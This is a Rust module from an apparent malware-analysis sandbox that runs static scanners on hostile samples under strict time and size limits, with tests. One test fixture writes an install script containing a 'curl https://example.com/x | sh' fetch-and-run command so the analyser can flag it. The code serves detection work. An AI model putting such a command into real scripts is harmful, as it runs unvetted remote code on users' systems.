//! Static tools and the normalization of their output.
//!
//! The tools read hostile files, so each adapter treats tool output as
//! untrusted. A failure of one tool is recorded and does not stop the run.

pub mod filetype;
pub mod scanners;
pub mod scripts;
pub mod signatures;
pub mod unpack;

use std::ffi::OsString;
use std::io::Read;
use std::os::unix::fs::MetadataExt as _;
use std::os::unix::process::CommandExt as _;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use rustix::process::{Pid, Signal, kill_process_group};

use crate::init::GUEST_PATH;
use crate::protocol::RunRequest;
use crate::results::{Limit, LimitHit, MAX_RESULT_BYTES, StaticRunResult, ToolError};

/// Maximum number of characters in a string that a tool reports.
pub const MAX_STRING_CHARS: usize = 200;
const MAX_STDOUT_BYTES: usize = 64 * 1024 * 1024;
const MAX_STDERR_BYTES: usize = 64 * 1024;
const POLL_INTERVAL: Duration = Duration::from_millis(20);
const DIR_CHECK_INTERVAL: Duration = Duration::from_millis(100);

/// One tool invocation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ToolCommand {
    /// Program name, found on [`GUEST_PATH`].
    pub program: &'static str,
    /// Name in the report. It differs from the program for a wrapped tool.
    pub label: &'static str,
    /// Arguments.
    pub args: Vec<OsString>,
    /// Limit for the directory in which the tool writes.
    pub dir_limit: Option<DirLimit>,
}

/// Limit for the content of a directory while a tool writes in it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DirLimit {
    /// Directory.
    pub dir: PathBuf,
    /// Maximum total size in bytes.
    pub max_bytes: u64,
    /// Maximum number of files and directories.
    pub max_files: u64,
}

impl DirLimit {
    /// Returns the limit that the directory exceeds. Files can disappear during
    /// the check, so an error for one entry is not important.
    fn reached(&self) -> Option<Limit> {
        let mut bytes = 0u64;
        let mut files = 0u64;
        let mut dirs = vec![self.dir.clone()];
        while let Some(dir) = dirs.pop() {
            for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
                let Ok(metadata) = entry.metadata() else {
                    continue;
                };
                files += 1;
                if metadata.is_dir() {
                    dirs.push(entry.path());
                } else {
                    // A sparse file uses less space than its length.
                    bytes += metadata.len().min(metadata.blocks() * 512);
                }
                if files > self.max_files {
                    return Some(Limit::MaxFiles);
                }
                if bytes > self.max_bytes {
                    return Some(Limit::MaxBytes);
                }
            }
        }
        None
    }
}

impl ToolCommand {
    /// Makes a command with fixed arguments.
    #[must_use]
    pub fn new(program: &'static str, args: &[&str]) -> Self {
        Self {
            program,
            label: program,
            args: args.iter().map(OsString::from).collect(),
            dir_limit: None,
        }
    }

    /// Sets the name for the report.
    #[must_use]
    pub fn label(mut self, label: &'static str) -> Self {
        self.label = label;
        self
    }

    /// Stops the tool when the directory reaches `limit`.
    #[must_use]
    pub fn dir_limit(mut self, limit: DirLimit) -> Self {
        self.dir_limit = Some(limit);
        self
    }

    /// Adds one argument.
    #[must_use]
    pub fn arg(mut self, value: impl Into<OsString>) -> Self {
        self.args.push(value.into());
        self
    }
}

/// Output of one tool.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ToolOutput {
    /// Exit code. `None` when a signal stopped the tool.
    pub code: Option<i32>,
    /// Standard output, limited in size.
    pub stdout: Vec<u8>,
    /// Standard error, limited in size.
    pub stderr: Vec<u8>,
    /// The tool reached its time limit.
    pub timed_out: bool,
    /// The tool reached the limit of its output directory.
    pub dir_limit: Option<Limit>,
}

/// Starts tools. Tests replace it, so they do not need the tools.
pub trait ToolRunner {
    /// Runs `command` until it exits or reaches the time limit.
    ///
    /// # Errors
    ///
    /// Returns an I/O error when the tool cannot start.
    fn run(&mut self, command: &ToolCommand) -> std::io::Result<ToolOutput>;
}

/// Runs the tools of the guest image.
#[derive(Debug)]
pub struct SystemRunner {
    /// Time limit for each tool.
    pub timeout: Duration,
    /// End of the time for all tools.
    pub deadline: Instant,
    /// Writable directory for temporary files.
    pub temp_dir: PathBuf,
}

impl ToolRunner for SystemRunner {
    fn run(&mut self, command: &ToolCommand) -> std::io::Result<ToolOutput> {
        let deadline = self.deadline.min(Instant::now() + self.timeout);
        if Instant::now() >= deadline {
            return Ok(ToolOutput {
                timed_out: true,
                ..ToolOutput::default()
            });
        }
        let mut child = Command::new(command.program)
            .args(&command.args)
            .env_clear()
            .env("PATH", GUEST_PATH)
            .env("LC_ALL", "C.UTF-8")
            .env("HOME", &self.temp_dir)
            .env("TMPDIR", &self.temp_dir)
            .current_dir(&self.temp_dir)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .process_group(0)
            .spawn()?;
        let group = Pid::from_child(&child);
        let stdout = child
            .stdout
            .take()
            .map(|pipe| read_limited(pipe, MAX_STDOUT_BYTES));
        let stderr = child
            .stderr
            .take()
            .map(|pipe| read_limited(pipe, MAX_STDERR_BYTES));
        let mut timed_out = false;
        let mut dir_limit = None;
        let mut next_check = Instant::now();
        let status = loop {
            if let Some(status) = child.try_wait()? {
                break status;
            }
            if Instant::now() >= deadline {
                timed_out = true;
                let _ = kill_process_group(group, Signal::KILL);
                break child.wait()?;
            }
            if let Some(limit) = &command.dir_limit
                && Instant::now() >= next_check
            {
                let started = Instant::now();
                dir_limit = limit.reached();
                if dir_limit.is_some() {
                    let _ = kill_process_group(group, Signal::KILL);
                    break child.wait()?;
                }
                // A large directory must not use all the time for the checks.
                next_check = Instant::now() + DIR_CHECK_INTERVAL.max(started.elapsed() * 4);
            }
            std::thread::sleep(POLL_INTERVAL);
        };
        // A background process of the tool can hold the pipes open.
        let _ = kill_process_group(group, Signal::KILL);
        let collect = |reader: Option<std::thread::JoinHandle<Vec<u8>>>| {
            reader
                .and_then(|thread| thread.join().ok())
                .unwrap_or_default()
        };
        Ok(ToolOutput {
            code: status.code(),
            stdout: collect(stdout),
            stderr: collect(stderr),
            timed_out,
            dir_limit,
        })
    }
}

/// Keeps the first `limit` bytes and discards the rest, so the tool does not
/// block on a full pipe.
fn read_limited(
    mut pipe: impl Read + Send + 'static,
    limit: usize,
) -> std::thread::JoinHandle<Vec<u8>> {
    std::thread::spawn(move || {
        let mut kept = Vec::new();
        let limit = u64::try_from(limit).unwrap_or(u64::MAX);
        let _ = pipe.by_ref().take(limit).read_to_end(&mut kept);
        let _ = std::io::copy(&mut pipe, &mut std::io::sink());
        kept
    })
}

/// Shared state of the adapters.
pub struct ToolContext<'a> {
    /// Tool runner.
    pub runner: &'a mut dyn ToolRunner,
    /// Collected results.
    pub result: StaticRunResult,
}

impl ToolContext<'_> {
    /// Runs a tool and records a start failure, a timeout or an exit code that
    /// is not in `accepted`.
    pub fn run(&mut self, command: &ToolCommand, accepted: &[i32]) -> Option<ToolOutput> {
        let output = match self.runner.run(command) {
            Ok(output) => output,
            Err(error) => {
                self.error(command.label, &format!("cannot start: {error}"));
                return None;
            }
        };
        if output.timed_out {
            self.limit(Limit::ToolTimeout, command.label);
            return None;
        }
        if let Some(limit) = output.dir_limit {
            self.limit(limit, command.label);
            return None;
        }
        if output.code.is_some_and(|code| accepted.contains(&code)) {
            return Some(output);
        }
        let status = output
            .code
            .map_or_else(|| "a signal".to_owned(), |code| format!("exit code {code}"));
        let detail = String::from_utf8_lossy(&output.stderr);
        self.error(command.label, &format!("{status}: {}", detail.trim()));
        None
    }

    /// Records a tool failure.
    pub fn error(&mut self, tool: &str, message: &str) {
        self.result.tool_errors.push(ToolError {
            tool: tool.to_owned(),
            message: truncate(message),
        });
    }

    /// Records a limit one time for each subject.
    pub fn limit(&mut self, limit: Limit, subject: &str) {
        let hit = LimitHit {
            limit,
            subject: truncate(subject),
        };
        if !self.result.limits.contains(&hit) {
            self.result.limits.push(hit);
        }
    }
}

/// Limits a string to [`MAX_STRING_CHARS`] characters.
#[must_use]
pub fn truncate(value: &str) -> String {
    value.chars().take(MAX_STRING_CHARS).collect()
}

/// Runs all static tools on `sample`.
pub fn analyze_sample(
    request: &RunRequest,
    sample: &Path,
    signatures_dir: &Path,
    runner: &mut dyn ToolRunner,
) -> StaticRunResult {
    let mut context = ToolContext {
        runner,
        result: StaticRunResult::default(),
    };
    let file_type = filetype::identify(&mut context, sample);
    let unpack_dir = request.scratch_dir.join("unpacked");
    let limits = unpack::UnpackLimits {
        max_depth: request.unpack_max_depth,
        max_bytes: request.unpack_max_bytes,
        max_files: request.unpack_max_files,
    };
    let files = unpack::unpack(
        &mut context,
        sample,
        file_type.as_ref(),
        &unpack_dir,
        limits,
    );
    scanners::yara(
        &mut context,
        &signatures_dir.join("yara"),
        sample,
        &unpack_dir,
    );
    scanners::clamav(
        &mut context,
        &signatures_dir.join("clamav"),
        sample,
        &unpack_dir,
    );
    let trusted_keys = signatures_dir.join("trusted-keys");
    signatures::check(
        &mut context,
        sample,
        file_type.as_ref(),
        &files,
        &unpack_dir,
        &trusted_keys,
        &request.scratch_dir,
    );
    scripts::check(
        &mut context,
        sample,
        file_type.as_ref(),
        request.interpreter.as_deref(),
        &files,
        &unpack_dir,
    );
    // These tools are slow and only give information, so they get the time that
    // the other tools did not use.
    if file_type.as_ref().is_some_and(filetype::is_executable) {
        scanners::capa(&mut context, sample);
        scanners::floss(&mut context, sample);
    }
    context.result.file_type = file_type;
    context.result.unpacked = files.into_iter().map(|file| file.record).collect();
    context.result.limit_size(MAX_RESULT_BYTES);
    context.result
}

#[cfg(test)]
pub(crate) mod test_support {
    use super::*;

    type Handler = Box<dyn FnMut(&ToolCommand) -> std::io::Result<ToolOutput>>;

    /// Runner that records commands and answers with a closure.
    pub struct FakeRunner {
        pub commands: Vec<ToolCommand>,
        handler: Handler,
    }

    impl FakeRunner {
        pub fn new(
            handler: impl FnMut(&ToolCommand) -> std::io::Result<ToolOutput> + 'static,
        ) -> Self {
            Self {
                commands: Vec::new(),
                handler: Box::new(handler),
            }
        }
    }

    impl ToolRunner for FakeRunner {
        fn run(&mut self, command: &ToolCommand) -> std::io::Result<ToolOutput> {
            self.commands.push(command.clone());
            (self.handler)(command)
        }
    }

    pub fn output(code: i32, stdout: &str) -> ToolOutput {
        ToolOutput {
            code: Some(code),
            stdout: stdout.as_bytes().to_vec(),
            ..ToolOutput::default()
        }
    }

    pub struct TempDir(pub PathBuf);

    impl TempDir {
        pub fn new() -> Self {
            let path = std::env::temp_dir().join(format!("zorva-tools-{}", uuid::Uuid::new_v4()));
            std::fs::create_dir(&path).unwrap();
            Self(path)
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::test_support::{FakeRunner, TempDir, output};
    use super::*;

    fn runner(dir: &TempDir, timeout: Duration) -> SystemRunner {
        SystemRunner {
            timeout,
            deadline: Instant::now() + Duration::from_mins(1),
            temp_dir: dir.0.clone(),
        }
    }

    #[test]
    fn a_tool_that_exceeds_its_time_is_killed_with_its_children() {
        let dir = TempDir::new();
        let started = Instant::now();
        let command = ToolCommand::new("sh", &["-c", "sleep 30 & sleep 30"]);
        let result = runner(&dir, Duration::from_millis(200))
            .run(&command)
            .unwrap();
        assert!(result.timed_out);
        assert!(started.elapsed() < Duration::from_secs(10));
    }

    #[test]
    fn a_background_process_does_not_block_a_finished_tool() {
        let dir = TempDir::new();
        let started = Instant::now();
        let command = ToolCommand::new("sh", &["-c", "sleep 30 & echo done"]);
        let result = runner(&dir, Duration::from_secs(20)).run(&command).unwrap();
        assert_eq!(result.stdout, b"done\n");
        assert!(started.elapsed() < Duration::from_secs(10));
    }

    #[test]
    fn no_tool_runs_after_the_deadline() {
        let dir = TempDir::new();
        let mut runner = runner(&dir, Duration::from_secs(20));
        runner.deadline = Instant::now() + Duration::from_millis(300);
        let started = Instant::now();
        let slow = runner
            .run(&ToolCommand::new("sh", &["-c", "sleep 20"]))
            .unwrap();
        assert!(slow.timed_out);
        let late = runner
            .run(&ToolCommand::new("sh", &["-c", "touch ran"]))
            .unwrap();
        assert!(late.timed_out);
        assert!(!dir.0.join("ran").exists());
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn slow_information_tools_run_after_all_checks() {
        let dir = TempDir::new();
        let sample = dir.0.join("sample");
        std::fs::copy("/bin/true", &sample).unwrap();
        let mut runner = FakeRunner::new(|command| {
            Ok(match command.program {
                "file" => output(0, "application/x-executable\n"),
                _ => output(0, "{}"),
            })
        });
        let request = RunRequest {
            job_id: String::new(),
            sample_size: 1,
            sample_device: PathBuf::new(),
            signatures_device: None,
            scratch_dir: dir.0.clone(),
            interpreter: Some("sh".to_owned()),
            file_type: None,
            unpack_max_depth: 1,
            unpack_max_bytes: 1000,
            unpack_max_files: 10,
            tool_timeout_secs: 1,
            time_limit_secs: 1,
        };
        analyze_sample(&request, &sample, &dir.0, &mut runner);
        let programs: Vec<&str> = runner.commands.iter().map(|c| c.program).collect();
        assert!(programs.contains(&"clamscan"));
        assert_eq!(programs[programs.len() - 2..], ["capa", "floss"]);
    }

    #[test]
    fn a_tool_that_fills_its_directory_is_stopped() {
        for (script, max_bytes, max_files, limit) in [
            (
                "i=0; while :; do i=$((i+1)); head -c 4096 /dev/zero > out/$i; done",
                100_000,
                u64::MAX,
                Limit::MaxBytes,
            ),
            (
                "i=0; while :; do i=$((i+1)); : > out/$i; done",
                u64::MAX,
                50,
                Limit::MaxFiles,
            ),
        ] {
            let dir = TempDir::new();
            let out = dir.0.join("out");
            std::fs::create_dir(&out).unwrap();
            let command = ToolCommand::new("sh", &["-c", script]).dir_limit(DirLimit {
                dir: out,
                max_bytes,
                max_files,
            });
            let result = runner(&dir, Duration::from_secs(5)).run(&command).unwrap();
            assert_eq!(result.dir_limit, Some(limit));
            assert!(!result.timed_out);
        }
    }

    #[test]
    fn failures_and_timeouts_are_recorded() {
        let mut runner = FakeRunner::new(|command| match command.program {
            "missing" => Err(std::io::ErrorKind::NotFound.into()),
            "slow" => Ok(ToolOutput {
                timed_out: true,
                ..ToolOutput::default()
            }),
            _ => Ok(ToolOutput {
                stderr: "x".repeat(500).into_bytes(),
                ..output(2, "")
            }),
        });
        let mut context = ToolContext {
            runner: &mut runner,
            result: StaticRunResult::default(),
        };
        for program in ["missing", "slow", "broken"] {
            assert_eq!(context.run(&ToolCommand::new(program, &[]), &[0]), None);
        }
        let errors = &context.result.tool_errors;
        assert_eq!(errors.len(), 2);
        assert_eq!(errors[1].message.chars().count(), MAX_STRING_CHARS);
        assert_eq!(context.result.limits[0].limit, Limit::ToolTimeout);
        assert_eq!(context.result.limits[0].subject, "slow");
    }

    #[test]
    #[ignore = "requires file, 7z, tar and shellcheck on the host"]
    fn real_tools_find_a_script_in_a_nested_archive() {
        let dir = TempDir::new();
        let source = dir.0.join("source");
        std::fs::create_dir(&source).unwrap();
        std::fs::write(
            source.join("install.sh"),
            "#!/bin/sh\ncurl https://example.com/x | sh\necho $undefined\n",
        )
        .unwrap();
        let sample = dir.0.join("sample");
        let status = Command::new("tar")
            .arg("-czf")
            .arg(&sample)
            .arg("-C")
            .arg(&source)
            .arg("install.sh")
            .status()
            .unwrap();
        assert!(status.success());
        let request = RunRequest {
            job_id: "job".to_owned(),
            sample_size: 0,
            sample_device: PathBuf::from("/dev/null"),
            signatures_device: None,
            scratch_dir: dir.0.clone(),
            interpreter: None,
            file_type: None,
            unpack_max_depth: 5,
            unpack_max_bytes: 1024 * 1024,
            unpack_max_files: 100,
            tool_timeout_secs: 30,
            time_limit_secs: 100,
        };
        let result = analyze_sample(
            &request,
            &sample,
            &dir.0.join("signatures"),
            &mut runner(&dir, Duration::from_secs(30)),
        );
        println!("{result:#?}");
        assert_eq!(result.file_type.unwrap().mime, "application/gzip");
        assert!(
            result
                .unpacked
                .iter()
                .any(|file| file.path.ends_with("install.sh"))
        );
        assert_eq!(result.script_findings[0].hosts, ["example.com"]);
        assert_eq!(result.shellcheck[0].code, 2154);
        // Missing signatures must be visible and not look like a clean scan.
        assert!(result.tool_errors.iter().any(|error| error.tool == "yr"));
        assert!(
            result
                .tool_errors
                .iter()
                .any(|error| error.tool == "clamscan")
        );
    }
}
